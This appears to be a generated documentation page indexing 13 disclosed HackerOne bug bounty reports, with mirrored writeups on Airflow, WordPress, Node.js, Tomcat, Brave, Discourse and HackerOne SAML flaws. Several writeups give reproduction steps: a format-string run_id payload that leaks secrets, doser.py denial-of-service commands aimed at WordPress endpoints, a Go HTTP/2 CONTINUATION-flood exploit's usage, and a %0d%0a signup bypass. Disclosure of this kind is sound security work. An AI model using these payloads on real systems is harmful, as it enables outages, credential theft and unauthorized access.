---
title: "Other / Uncategorized"
description: "13 disclosed Other / Uncategorized reports."
sidebar:
  order: 1
  badge:
    text: "13"
---

**13** disclosed reports classified as **Other / Uncategorized**.

Severity breakdown: <span class="sev sev-critical">critical</span> 3 · <span class="sev sev-high">high</span> 10

### [CVE-2022-40604: Apache Airflow: Format String Vulnerability](https://hackerone.com/reports/1707287)

<span class="sev sev-critical">critical</span> **Internet Bug Bounty** by leixiao · $8,000 · HackerOne · disclosed 2025-01-18 · CVE-2022-40604

There is a format string vulnerability in Apache Airflow versions 2.3.0 through 2.3.4 in the src/airflow/utils/log/file_task_handler.py file. The vulnerability was caused by unnecessary formatting of a URL, which could allow for information extraction.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
There is a Format String Vulnerability in src/airflow/utils/log/file_task_handler.py 

> url = os.path.join("http://{ti.hostname}:{worker_log_server_port}/log", log_relative_path).format(
>   ti=ti, worker_log_server_port=conf.get('logging', 'WORKER_LOG_SERVER_PORT')
> )

 In the above code, I can control some part of the `log_relative_path`, because `log_relative_path` is made up of `run_id` and other things.

Attack steps:
1. Enter the DAGs menu, Choose any DAG, select `Trigger DAG w/ config`.
2. Set the run_id to `{ti.task.__class__.__init__.__globals__[conf].__dict__}` and trigger it.
3. Enter the `/xcom/list/` page, click to enter the corresponding task page.
4. Click the `Log` option and capture the packet, you will get a request similar to the following:
`/get_logs_with_metadata?dag_id=example_xcom&task_id=push_by_returning&map_index=-1&execution_date=2022-08-29T13%3A25%3A11%2B00%3A00&try_number=1&metadata=null`
5. Modify `try_number` to a nonexistent value, such as 9999, such as:
`/get_logs_with_metadata?dag_id=example_xcom&task_id=push_by_returning&map_index=-1&execution_date=2022-08-29T13%3A25%3A11%2B00%3A00&try_number=9999&metadata=null`
6. Paste the modified url into the browser for access

## Impact

Attacker  can get a lot of sensitive information through this vulnerability, such as `secret_key`, database connection string, various configurations. 
Can forge identity by the `secret_key`, can get the database password by database connection string, etc. Moreover, this vulnerability can be triggered by any DAG and exists in the production environment, so I think it's critical.
```

</details>

---

### [WordPress application vulnerable to DoS attack via wp-cron.php](https://hackerone.com/reports/1888723)

<span class="sev sev-critical">critical</span> **U.S. Dept Of Defense** by 0r10nh4ck · HackerOne · disclosed 2023-04-14

The WordPress application was vulnerable to a Denial of Service (DoS) attack via the wp-cron.php script, which could be exploited by sending a large number of requests to the script, causing it to consume excessive resources and overload the server, potentially leading to data loss and downtime. The vulnerability was mitigated by disabling the default wp-cron.php script and setting up a server-side cron job instead.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
**Description:**
Hi team,

The WordPress application is vulnerable to a Denial of Service (DoS) attack via the wp-cron.php script. This script is used by WordPress to perform scheduled tasks, such as publishing scheduled posts, checking for updates, and running plugins.

An attacker can exploit this vulnerability by sending a large number of requests to the wp-cron.php script, causing it to consume excessive resources and overload the server. This can lead to the application becoming unresponsive or crashing, potentially causing data loss and downtime.

I found this vulnerability at https://████████ endpoint.

## References

https://developer.wordpress.org/plugins/cron/

## Impact

A successful attack on this vulnerability can result in the following consequences:

    - Denial of Service (DoS) attacks, rendering the application unavailable.
    - Server overload and increased resource usage, leading to slow response times or application crashes.
   -  Potential data loss and downtime.

## System Host(s)
██████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
1. Get the doser.py script at https://github.com/Quitten/doser.py
2. Use this command to run the script:
ʼʼʼ
python3 doser.py -t 999 -g 'https://█████/wp-cron.php'
ʼʼʼ
3. Go to https://████ after 1000 requests of the doser.py script.
4. The site returns code 502.
5. See the video PoC.

## Suggested Mitigation/Remediation Actions
To mitigate this vulnerability, it is recommended to disable the default WordPress wp-cron.php script and set up a server-side cron job instead.
Here are the steps to disable the default wp-cron.php script and set up a server-side cron job:

   1.  Access your website's root directory via FTP or cPanel File Manager.
   2.  Locate the wp-config.php file and open it for editing.
   3.  Add the following line of code to the file, just before the line that says "That's all, stop editing! Happy publishing.":
ʼʼʼ
define('DISABLE_WP_CRON', true);
ʼʼʼ
   4.  Save the changes to the wp-config.php file.
   5. Set up a server-side cron job to run the wp-cron.php script at the desired interval. This can be done using the server's control panel or by editing the server's crontab file.
```

</details>

---

### [DoS at █████(CVE-2018-6389)](https://hackerone.com/reports/1887996)

<span class="sev sev-critical">critical</span> **U.S. Dept Of Defense** by a4hamkhan · HackerOne · disclosed 2023-03-24 · CVE-2018-6389

A vulnerability in WordPress allowed unauthenticated attackers to launch a denial of service attack by listing a large number of registered .js files from wp-includes/script-loader.php. The vulnerability was assigned CVE-2018-6389. Attackers could use this function to deplete server resources and launch denial of service attacks. A tool was available to implement the attack. No affected products or versions were mentioned, and no mitigation or remediation actions were suggested.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
**Description:**

Unauthenticated attackers can cause a denial of service (resource consumption) listing a large number of registered .js files (from wp-includes/script-loader.php)

Vulnerable Url : https://██████████/wp-admin/load-scripts.php?load=eutil,common,wp-a11y,sack,quicktag,colorpicker,editor,wp-fullscreen-stu,wp-ajax-response,wp-api-request,wp-pointer,autosave,heartbeat,wp-auth-check,wp-lists,prototype,scriptaculous-root,scriptaculous-builder,scriptaculous-dragdrop,scriptaculous-effects,scriptaculous-slider,scriptaculous-sound,scriptaculous-controls,scriptaculous,cropper,jquery,jquery-core,jquery-migrate,jquery-ui-core,jquery-effects-core,jquery-effects-blind,jquery-effects-bounce,jquery-effects-clip,jquery-effects-drop,jquery-effects-explode,jquery-effects-fade,jquery-effects-fold,jquery-effects-highlight,jquery-effects-puff,jquery-effects-pulsate,jquery-effects-scale,jquery-effects-shake,jquery-effects-size,jquery-effects-slide,jquery-effects-transfer,jquery-ui-accordion,jquery-ui-autocomplete,jquery-ui-button,jquery-ui-datepicker,jquery-ui-dialog,jquery-ui-draggable,jquery-ui-droppable,jquery-ui-menu,jquery-ui-mouse,jquery-ui-position,jquery-ui-progressbar,jquery-ui-resizable,jquery-ui-selectable,jquery-ui-selectmenu,jquery-ui-slider,jquery-ui-sortable,jquery-ui-spinner,jquery-ui-tabs,jquery-ui-tooltip,jquery-ui-widget,jquery-form,jquery-color,schedule,jquery-query,jquery-serialize-object,jquery-hotkeys,jquery-table-hotkeys,jquery-touch-punch,suggest,imagesloaded,masonry,jquery-masonry,thickbox,jcrop,swfobject,moxiejs,plupload,plupload-handlers,wp-plupload,swfupload,swfupload-all,swfupload-handlers,comment-repl,json2,underscore,backbone,wp-util,wp-sanitize,wp-backbone,revisions,imgareaselect,mediaelement,mediaelement-core,mediaelement-migrat,mediaelement-vimeo,wp-mediaelement,wp-codemirror,csslint,jshint,esprima,jsonlint,htmlhint,htmlhint-kses,code-editor,wp-theme-plugin-editor,wp-playlist,zxcvbn-async,password-strength-meter,user-profile,language-chooser,user-suggest,admin-ba,wplink,wpdialogs,word-coun,media-upload,hoverIntent,customize-base,customize-loader,customize-preview,customize-models,customize-views,customize-controls,customize-selective-refresh,customize-widgets,customize-preview-widgets,customize-nav-menus,customize-preview-nav-menus,wp-custom-header,accordion,shortcode,media-models,wp-embe,media-views,media-editor,media-audiovideo,mce-view,wp-api,admin-tags,admin-comments,xfn,postbox,tags-box,tags-suggest,post,editor-expand,link,comment,admin-gallery,admin-widgets,media-widgets,media-audio-widget,media-image-widget,media-gallery-widget,media-video-widget,text-widgets,custom-html-widgets,theme,inline-edit-post,inline-edit-tax,plugin-install,updates,farbtastic,iris,wp-color-picker,dashboard,list-revision,media-grid,media,image-edit,set-post-thumbnail,nav-menu,custom-header,custom-background,media-gallery,svg-painter

**Vulnerability**

An attacker can now use the below tool to implement the attack
- https://github.com/quitten/doser.py
command : python3 doser.py -g "https://██████/wp-admin/load-scripts.php?load=eutil,common,wp-a11y,sack,quicktag,colorpicker,editor,wp-fullscreen-stu,wp-ajax-response,wp-api-request,wp-pointer,autosave,heartbeat,wp-auth-check,wp-lists,prototype,scriptaculous-root,scriptaculous-builder,scriptaculous-dragdrop,scriptaculous-effects,scriptaculous-slider,scriptaculous-sound,scriptaculous-controls,scriptaculous,cropper,jquery,jquery-core,jquery-migrate,jquery-ui-core,jquery-effects-core,jquery-effects-blind,jquery-effects-bounce,jquery-effects-clip,jquery-effects-drop,jquery-effects-explode,jquery-effects-fade,jquery-effects-fold,jquery-effects-highlight,jquery-effects-puff,jquery-effects-pulsate,jquery-effects-scale,jquery-effects-shake,jquery-effects-size,jquery-effects-slide,jquery-effects-transfer,jquery-ui-accordion,jquery-ui-autocomplete,jquery-ui-button,jquery-ui-datepicker,jquery-ui-dialog,jquery-ui-draggable,jquery-ui-droppable,jquery-ui-menu,jquery-ui-mouse,jquery-ui-position,jquery-ui-progressbar,jquery-ui-resizable,jquery-ui-selectable,jquery-ui-selectmenu,jquery-ui-slider,jquery-ui-sortable,jquery-ui-spinner,jquery-ui-tabs,jquery-ui-tooltip,jquery-ui-widget,jquery-form,jquery-color,schedule,jquery-query,jquery-serialize-object,jquery-hotkeys,jquery-table-hotkeys,jquery-touch-punch,suggest,imagesloaded,masonry,jquery-masonry,thickbox,jcrop,swfobject,moxiejs,plupload,plupload-handlers,wp-plupload,swfupload,swfupload-all,swfupload-handlers,comment-repl,json2,underscore,backbone,wp-util,wp-sanitize,wp-backbone,revisions,imgareaselect,mediaelement,mediaelement-core,mediaelement-migrat,mediaelement-vimeo,wp-mediaelement,wp-codemirror,csslint,jshint,esprima,jsonlint,htmlhint,htmlhint-kses,code-editor,wp-theme-plugin-editor,wp-playlist,zxcvbn-async,password-strength-meter,user-profile,language-chooser,user-suggest,admin-ba,wplink,wpdialogs,word-coun,media-upload,hoverIntent,customize-base,customize-loader,customize-preview,customize-models,customize-views,customize-controls,customize-selective-refresh,customize-widgets,customize-preview-widgets,customize-nav-menus,customize-preview-nav-menus,wp-custom-header,accordion,shortcode,media-models,wp-embe,media-views,media-editor,media-audiovideo,mce-view,wp-api,admin-tags,admin-comments,xfn,postbox,tags-box,tags-suggest,post,editor-expand,link,comment,admin-gallery,admin-widgets,media-widgets,media-audio-widget,media-image-widget,media-gallery-widget,media-video-widget,text-widgets,custom-html-widgets,theme,inline-edit-post,inline-edit-tax,plugin-install,updates,farbtastic,iris,wp-color-picker,dashboard,list-revision,media-grid,media,image-edit,set-post-thumbnail,nav-menu,custom-header,custom-background,media-gallery,svg-painter" -t 999

## Impact

Attackers can use this vulnerable function to deplete server resources and launch denial of service attacks.

## System Host(s)
███████

## Affected Product(s) and Version(s)


## CVE Numbers
CVE-2018-6389

## Steps to Reproduce
1. clone this tool https://github.com/quitten/doser.py
2. now go to the directory of the cloned tool
3. now execute this command :
python3 doser.py -g "https://█████/wp-admin/load-scripts.php?load=eutil,common,wp-a11y,sack,quicktag,colorpicker,editor,wp-fullscreen-stu,wp-ajax-response,wp-api-request,wp-pointer,autosave,heartbeat,wp-auth-check,wp-lists,prototype,scriptaculous-root,scriptaculous-builder,scriptaculous-dragdrop,scriptaculous-effects,scriptaculous-slider,scriptaculous-sound,scriptaculous-controls,scriptaculous,cropper,jquery,jquery-core,jquery-migrate,jquery-ui-core,jquery-effects-core,jquery-effects-blind,jquery-effects-bounce,jquery-effects-clip,jquery-effects-drop,jquery-effects-explode,jquery-effects-fade,jquery-effects-fold,jquery-effects-highlight,jquery-effects-puff,jquery-effects-pulsate,jquery-effects-scale,jquery-effects-shake,jquery-effects-size,jquery-effects-slide,jquery-effects-transfer,jquery-ui-accordion,jquery-ui-autocomplete,jquery-ui-button,jquery-ui-datepicker,jquery-ui-dialog,jquery-ui-draggable,jquery-ui-droppable,jquery-ui-menu,jquery-ui-mouse,jquery-ui-position,jquery-ui-progressbar,jquery-ui-resizable,jquery-ui-selectable,jquery-ui-selectmenu,jquery-ui-slider,jquery-ui-sortable,jquery-ui-spinner,jquery-ui-tabs,jquery-ui-tooltip,jquery-ui-widget,jquery-form,jquery-color,schedule,jquery-query,jquery-serialize-object,jquery-hotkeys,jquery-table-hotkeys,jquery-touch-punch,suggest,imagesloaded,masonry,jquery-masonry,thickbox,jcrop,swfobject,moxiejs,plupload,plupload-handlers,wp-plupload,swfupload,swfupload-all,swfupload-handlers,comment-repl,json2,underscore,backbone,wp-util,wp-sanitize,wp-backbone,revisions,imgareaselect,mediaelement,mediaelement-core,mediaelement-migrat,mediaelement-vimeo,wp-mediaelement,wp-codemirror,csslint,jshint,esprima,jsonlint,htmlhint,htmlhint-kses,code-editor,wp-theme-plugin-editor,wp-playlist,zxcvbn-async,password-strength-meter,user-profile,language-chooser,user-suggest,admin-ba,wplink,wpdialogs,word-coun,media-upload,hoverIntent,customize-base,customize-loader,customize-preview,customize-models,customize-views,customize-controls,customize-selective-refresh,customize-widgets,customize-preview-widgets,customize-nav-menus,customize-preview-nav-menus,wp-custom-header,accordion,shortcode,media-models,wp-embe,media-views,media-editor,media-audiovideo,mce-view,wp-api,admin-tags,admin-comments,xfn,postbox,tags-box,tags-suggest,post,editor-expand,link,comment,admin-gallery,admin-widgets,media-widgets,media-audio-widget,media-image-widget,media-gallery-widget,media-video-widget,text-widgets,custom-html-widgets,theme,inline-edit-post,inline-edit-tax,plugin-install,updates,farbtastic,iris,wp-color-picker,dashboard,list-revision,media-grid,media,image-edit,set-post-thumbnail,nav-menu,custom-header,custom-background,media-gallery,svg-painter" -t 999

## Suggested Mitigation/Remediation Actions
```

</details>

---

### [Timeout-based race conditions make Uint8Array/Buffer.alloc non-zerofilled](https://hackerone.com/reports/3405778)

<span class="sev sev-high">high</span> **Node.js** by chalker · HackerOne · disclosed 2026-02-12 · CVE-2025-55131

A flaw in Node.js's buffer allocation logic was discovered, where buffers allocated with `Buffer.alloc` and other `TypedArray` instances like `Uint8Array` may contain leftover data from previous operations under specific timing conditions.

---

### [Application Level DoS - Large Markdown Payload in Reply Section Leading to Resource Exhaustion](https://hackerone.com/reports/3058919)

<span class="sev sev-high">high</span> **Discourse** by theteatoast · HackerOne · disclosed 2025-10-18

A Denial of Service (DoS) vulnerability was identified in the reply section of the web application. Submitting an excessively large markup payload (approximately 800,000 characters) resulted in the server taking 30 seconds to respond before returning an HTTP/2 502 Bad Gateway error, indicating potential resource exhaustion or backend service failure.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Summary:

An application level Denial of Service (DoS) vulnerability was identified in the reply section on https://try.discourse.org

By submitting an excessively large markup payload (~800,000 characters), the server takes 30 seconds to respond before returning an HTTP/2 502 Bad Gateway error. This indicates potential resource exhaustion or backend service failure, which could be exploited to degrade or disrupt website availability.

## Attack Scenario:

If an attacker automates this request using multiple parallel requests (e.g., via Burp Intruder, Python scripts, or a botnet), it can cause severe resource exhaustion.

The backend service will be overwhelmed, leading to widespread downtime, preventing legitimate users from accessing the forum.

## Steps To Reproduce:
1. Login with valid credentials on `https://try.discourse.org`

2. Navigate to the default discobot grettings message.
{F4182648}

3. Reply the message with the following paylod while intercepting the request: `https://github.com/theteatoast/theteatoast.github.io/blob/main/payload.txt`
{F4182646}

4. Repeat the request and observe that the server takes ~30 seconds before responding with 502.
{F4182647}

##Video POC:
{F4182629}

##Suggested Mitigation:

1. Implement input length restrictions on replies to prevent excessive payload sizes.

2. Introduce rate-limiting and request throttling to mitigate automated abuse.

3. Optimize backend request handling to reject large payloads early before processing.

##Note:

This Proof of Concept (PoC) was performed solely for demonstration purposes, with no intent to harm the system. I ensured minimal impact while testing.

## Impact

1. Attackers can exploit this to cause severe delays and temporary or prolonged service disruption.

2. The lack of input validation allows attackers to send multiple large requests in parallel, leading to backend resource exhaustion.

3. If automated, this attack could render the forum completely inaccessible.
```

</details>

---

### [[CVE-2025-27220] ReDoS in CGI::Util#escapeElement](https://hackerone.com/reports/3023605)

<span class="sev sev-high">high</span> **Internet Bug Bounty** by svalkanov · HackerOne · disclosed 2025-04-30 · CVE-2025-27220

The cgi gem contains a vulnerability in the CGI::Util#escapeElement method that is susceptible to Regular Expression Denial of Service (ReDoS). This vulnerability has been assigned the CVE identifier CVE-2025-27220. Users are advised to upgrade the cgi gem to address this issue.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
I've made a report at https://hackerone.com/reports/2890322

> There is a possibility for Regular expression Denial of Service(ReDoS) by in the cgi gem

## Impact

The regular expression used in CGI::Util#escapeElement is vulnerable to ReDoS. The crafted input could lead to a high CPU consumption.
```

</details>

---

### [Incorrect security UI of files' download source on brave MacOS](https://hackerone.com/reports/2888770)

<span class="sev sev-high">high</span> **Brave Software** by syarif07 · HackerOne · disclosed 2025-01-16 · CVE-2025-23086

The incorrect display of the download source in the Brave download alert was identified. Instead of displaying the actual source of the downloaded file, the browser displayed the referrer header value, which could have misled users into believing the file was from a trusted source.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Summary:
This vulnerability involves the incorrect display of the download source in the Brave download alert. Instead of displaying the actual source of the downloaded file, the browser displays the referrer header value, which may mislead the user into believing that the file is from a trusted source. This behavior creates a potential security risk as it could allow attackers to trick users into downloading malicious files.

## Products affected: 
Brave is up to date
Version 1.73.97 Chromium: 131.0.6778.108 (Official Build) (arm64)

## Steps To Reproduce:
1. Victim visit: https://ybt01.github.io/upload/google.html#
2. Victim click `click me to download google apk` and will pop up download location with wrong files origin

{F3826618}

## POC 
{F3826622}

## Expected result

The origin source on the download pop up should accurately reflect the actual source of the downloaded file, indicating the URL from which the file was downloaded directly (e.g., https://ybt01.github.io).

## Actual Result

The origin source on the pop up displays the URL of the referring page (e.g., https://google.com), thus misleading the user about the actual source of the downloaded file.

## Supporting Material/References:
This issue is similar to the one in the report: https://issues.chromium.org/issues/352681108 
but this is a different case because in chrome it is not affected. and in brave it is affected in the download pop up while in the chromium report it is affected in chrome: //downloads. However, in terms of impact and scenario this case is similar.

## Impact

This vulnerability can significantly impact user security by providing misleading information about file downloads. Users may unknowingly trust files downloaded from malicious sources, believing they originated from reputable domains. This can facilitate the distribution of malware and other harmful software, especially in targeted attacks by Advanced Persistent Threat (APT) groups or malicious websites that employ social engineering tactics. As a result, the risk of unintentional malware installation on user systems increases, undermining the overall security posture of users.
```

</details>

---

### [important: Apache HTTP Server: Crash resulting in Denial of Service in mod_proxy via a malicious request (CVE-2024-38477)](https://hackerone.com/reports/2585375)

<span class="sev sev-high">high</span> **Internet Bug Bounty** by orange · $4,920 · HackerOne · disclosed 2024-07-13 · CVE-2024-38477

important: Apache HTTP Server: Crash resulting in Denial of Service in mod_proxy via a malicious request (CVE-2024-38477)

A null pointer dereference vulnerability was discovered in mod_proxy in Apache HTTP Server versions 2.4.59 and earlier. This vulnerability allowed an attacker to crash the server by sending a malicious request. The issue was reported to the Apache Software Foundation and was fixed in version 2.4.60, which was released on July 1, 2024.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
I reported this vulnerability through the official Apache HTTP Server security email on April 1, 2024, and received a fix along with a CVE number on July 1, 2024. You can check detailed information from there:
> https://httpd.apache.org/security/vulnerabilities_24.html

## Impact

null pointer dereference in mod_proxy in Apache HTTP Server 2.4.59 and earlier allows an attacker to crash the server via a malicious request.

Users are recommended to upgrade to version 2.4.60, which fixes this issue.
```

</details>

---

### [CVE-2024-34750 Apache Tomcat DoS vulnerability in HTTP/2 connector](https://hackerone.com/reports/2586226)

<span class="sev sev-high">high</span> **Internet Bug Bounty** by devme4f · $4,920 · HackerOne · disclosed 2024-07-05 · CVE-2024-34750

CVE-2024-34750: Apache Tomcat Denial of Service Vulnerability

A vulnerability was discovered in Apache Tomcat versions between 11.0.0-M1 and 11.0.0-M20, 10.1.0-M1 and 10.1.24, and 9.0.0-M1 and 9.0.89. When processing an HTTP/2 stream, Tomcat did not handle some cases of excessive HTTP headers correctly. This led to a miscounting of active HTTP/2 streams, which in turn led to the use of an incorrect infinite timeout, allowing connections to remain open that should have been closed.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
Hello IBB team, i would like to submit a report about Apache Tomcat DoS vulnerability that i have reported to the Tomcat team, which was assigned to CVE-2024-34750 and disclosed yesterday.

**Details:**
When processing an HTTP/2 stream, Tomcat did not handle some cases of excessive HTTP headers correctly. This led to a miscounting of active HTTP/2 streams which in turn led to the use of an incorrect infinite timeout which allowed connections to remain open which should have been closed.

**Here is the email thread that i contacted the security team:**
██████████

## Impact

Since HTTP/2 connections are left open indefinitely, depending on configuration the DoS is caused either by the server running out of memory or by the open connections reaching maxConnections.
```

</details>

---

### [Assertion failed in node::http2::Http2Session::~Http2Session() leads to HTTP/2 server crash](https://hackerone.com/reports/2453328)

<span class="sev sev-high">high</span> **Internet Bug Bounty** by bart · $3,645 · HackerOne · disclosed 2024-04-29 · CVE-2024-27983

The Node.js HTTP/2 server was affected by a vulnerability that caused it to crash instantly after receiving a small number of HTTP/2 frames. The issue was caused by a race condition that occurred when the Http2Session destructor was triggered while header frames were still being processed, leaving data in the nghttp2 memory after a reset. This vulnerability affected all active release lines of Node.js, including versions 18.x, 20.x, and 21.x.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
An attacker can make the Node.js HTTP/2 server completely unavailable by sending a small amount of HTTP/2 frames packets with a few HTTP/2 frames inside. It is possible to leave some data in nghttp2 memory after reset when headers with HTTP/2 CONTINUATION frame are sent to the server and then a TCP connection is abruptly closed by the client triggering the Http2Session destructor while header frames are still being processed (and stored in memory) causing a race condition.

* Advisory: https://nodejs.org/en/blog/vulnerability/april-2024-security-releases
* HackerOne report: 2319584

## Impact

Server crashes instantly after sending a few HTTP/2 frames.
```

</details>

---

### [Denial of Service caused by HTTP/2 CONTINUATION Flood](https://hackerone.com/reports/2334401)

<span class="sev sev-high">high</span> **Internet Bug Bounty** by bart · $4,860 · HackerOne · disclosed 2024-04-22 · CVE-2024-24549

A denial of service vulnerability was discovered in Apache Tomcat versions 11.0.0-M1 to 11.0.0-M16, 10.1.0-M1 to 10.1.18, 9.0.0-M1 to 9.0.85, and 8.5.0 to 8.5.98. The vulnerability was caused by the way Tomcat processed HTTP/2 requests that exceeded configured limits for headers. A fix was released in versions 11.0.0-M17, 10.1.19, 9.0.86, and 8.5.99.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
I sent the following report to Apache Tomcat Security Team. They confirmed the report and assigned CVE-2024-24549. I'd like to ask if this is eligible for a bounty.

I'd like to report a DoS vulnerability in Tomcat. I tested 10.1.18 and 11.0 (tomcat:latest and tomcat:11.0 docker images respectively) and it seems that both are vulnerable.

An attacker can send headers using HTTP/2 CONTINUATION frames up to the limit of header bytes, header size and connection overhead so that connection is not dropped by a server (GOAWAY/ENHANCE_YOUR_CALM). Once frames are sent a connection is left intact and a new connection starts. After a few connections like these the server crashes with (java.lang.OutOfMemoryError: Java heap space) in the code connected to HPackHuffman decoding.

The lack of experience with Java does not allow me to debug this properly to give you a definitive answer what is causing the problem however here is my best guess:
* When sending HEADERS + N * CONTINUATION frames are sent the actual headers are stored in memory.
* When TCP connection is idle (and possibly when connection is dropped) the headers stay in memory.
* Because of this even a small number of connections are able to occupy hundreds of MB of server memory.

I'm attaching an exploit (in Golang) with reproduction steps:
* Start tomcat docker container (-m 800m limits memory to 800MB just to prove the point faster):
    `docker run -m 800m -d -p 7777:8080 --name tomcat tomcat:latest`
* SSH into a container to enable HTTP/2 (https://tomcat.apache.org/tomcat-8.5-doc/config/http.html#HTTP/2_Support).
* Stop and start container to pick up new config:
    `docker stop tomcat`
    `docker start tomcat`
* Run exploit:
    `go run exploit.go -address "[ip]:7777" -connections 50`

To test it I started a remote EC2 server. After a few seconds after the exploit starts the server becomes unresponsive, CPU goes to 100% and memory usage fills quickly (observe with docker stats). After a few seconds you'll see OOM errors in catalina log (see attachment). While the CPU will drop to 0% soon, no new connections will be processed by the server even when the exploit is not running anymore.

Here's how exploit.go works:
* It pregenerates 100 headers, each 10 chars long.
* It starts connections (-connections flag means how many active connections can be running at a time). Each connection:
    * Sends HEADERS frame.
    * Sends 8 CONTINUATION frames, each consists of 100 random headers (10 chars name and 10 chars value). These params are almost reaching the header size limits but not exceeding them so connection is not dropped.
    * Once headers are sent, connection is left intact and new connection starts.

It seems that finding a reason why the server is crashing can be challenging for the server admin because even a single full HTTP request is not made (note that the last CONTINUATION frame doesn't have END_HEADERS flag) so they won't see HTTP requests in the logs. I'm not aware of any configuration params that can prevent this attack. Thus, it seems the only mitigation is turning off HTTP/2 support (or code fix).

## Impact

It causes a server crash so complete availability loss.
```

</details>

---

### [HackerOne SAML signup domain enforcement bypass results in unauthorized access to HackerOne PullRequest organization](https://hackerone.com/reports/2101076)

<span class="sev sev-high">high</span> **HackerOne** by 0xacb · HackerOne · disclosed 2024-02-04

A vulnerability was discovered where SAML signup domain enforcement for new signups belonging to SAML-enabled organizations could be bypassed by appending control characters, allowing unauthorized access. This was leveraged to access the HackerOne PullRequest organization and view source code in pull requests. It was found email domains enforced by HackerOne SSO were not allowed for regular registration, but appending "%0d%0a" to the email parameter allowed the request to complete. Then logging in with the actual email worked, pending email verification. Since hackerone.com is a domain part of a SAML-enabled organization, creating accounts with @hackerone.com emails and getting one clicked allowed PullRequest access via "Sign in with HackerOne". This gave source code access. To mitigate, the email address should be normalized in the signup endpoint and access to PullRequest should require manual approval for @hackerone.com accounts.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
**Summary:**

SAML signup domain enforcement for new signups that belong to a SAML-enabled organization can be bypassed with trailing control characters. While the described issue affects all organizations with this feature enabled, it's possible to leverage it to access the PullRequest HackerOne organization, giving a real attacker access to HackerOne source code in Pull Requests.

**Description:**

When signing up on hackerone.com, email domains enforced by HackerOne SSO are not allowed for regular registration. The request to `/POST users` returns a redirect to the SSO provider:

ʼʼʼ
POST /users HTTP/1.1
Host: hackerone.com
...

user%5Bname%5D=[NAME]&user%5Busername%5D=[USERNAME]&user%5Bemail%5D=email%40example.com&user%5Bpassword%5D=[PASSWORD]&user%5Bpassword_confirmation%5D=[PASSWORD]
ʼʼʼ

ʼʼʼjson
{"redirect_path":"/users/saml/sign_in?email=email%40example.com"}
ʼʼʼ

However, adding a `%0d%0a` in the end of the email param will make the request go through:

ʼʼʼ
POST /users HTTP/1.1
Host: hackerone.com
...

user%5Bname%5D=[NAME]&user%5Busername%5D=[USERNAME]&user%5Bemail%5D=email%40example.com%0d%0a&user%5Bpassword%5D=[PASSWORD]&user%5Bpassword_confirmation%5D=[PASSWORD]
ʼʼʼ

ʼʼʼjson
{"redirect_path":"/users/sign_in","errors":{}}
ʼʼʼ

Then, logging in with the actual email `email@example.com` will work, but email verification is then enforced. Accessing the account will work if the email owner clicks on the HackerOne standard verification email sometime in the future.

Since hackerone.com is a domain part of a SAML-enabled organization itself, if an attacker creates multiple accounts that will send legitimate verification emails to `@hackerone.com` users and one clicks it, accessing PullRequest via `Sign in with HackerOne` on https://app.pullrequest.com/login, will then allow source code access.

The following steps were followed along with @jobert to create a `j@hackerone.com` account that will then allow access to PullRequest:

{F2581722}

### Steps To Reproduce

1. Go to https://hackerone.com 
2. Signup as the attacker with a `@hackerone.com` email you control, e.g. `x@hackerone.com` or `x+test@hackerone.com`, notice that this will redirect you to the SSO login
3. Try to signup again and intercept the request to `POST /users` and add the `%0d%0a` in the end of the email parameter
4. As the victim, click the confirmation email in a separate session
5. As the attacker on the original session, log in with the password you chose for the account
6. Go to https://app.pullrequest.com/login and click `Sign in with HackerOne`
7. You'll have access to all pull requests of HackerOne infrastructure codebase, including source code access

## Impact

An attacker can bypass the signup SAML enforcement for any organization on HackerOne, including HackerOne organization itself which leads to source code access. Verifying the email is the only interaction step, but an actual attack could be feasible.

On the other hand, when SAML accounts are provisioned for any organization, the previous sessions are revoked, but not API keys. So an attacker who can pre-stage an account on HackerOne and generate API keys will keep backdoor access to the account until the API keys are rotated explicitly by the victim, which could mean forever for specific accounts that will never rotate the API keys.

## Suggested mitigations

- Correctly strip and normalize the email address that is being processed in the signup endpoint to check if SAML is enforced
- Don't give access to anyone with an `@hackerone.com` email address to PullRequest without manual approval or account flags

## Notes:

- No source code was stored locally while performing this testing
- The accounts created while testing were `j@hackerone.com` and `0xacb@hackerone.com`
- The `0xacb@hackerone.com` was created around 18 months ago - I didn't realize any impact until now after showing this behavior to @jobert during h1-702-2023
```

</details>

---

### [Ability to  bypass Admin override on Cloudflare WARP Android](https://hackerone.com/reports/2043885)

<span class="sev sev-high">high</span> **Cloudflare Public Bug Bounty** by harshdranjan · $1,100 · HackerOne · disclosed 2023-09-07 · CVE-2023-3747

A security vulnerability allowed an attacker with local access to an Android device running Cloudflare WARP to bypass the Admin override feature by changing the device's date and time settings. This allowed the attacker to extend the maximum allowed disconnected time of the WARP client granted by an override code.

---
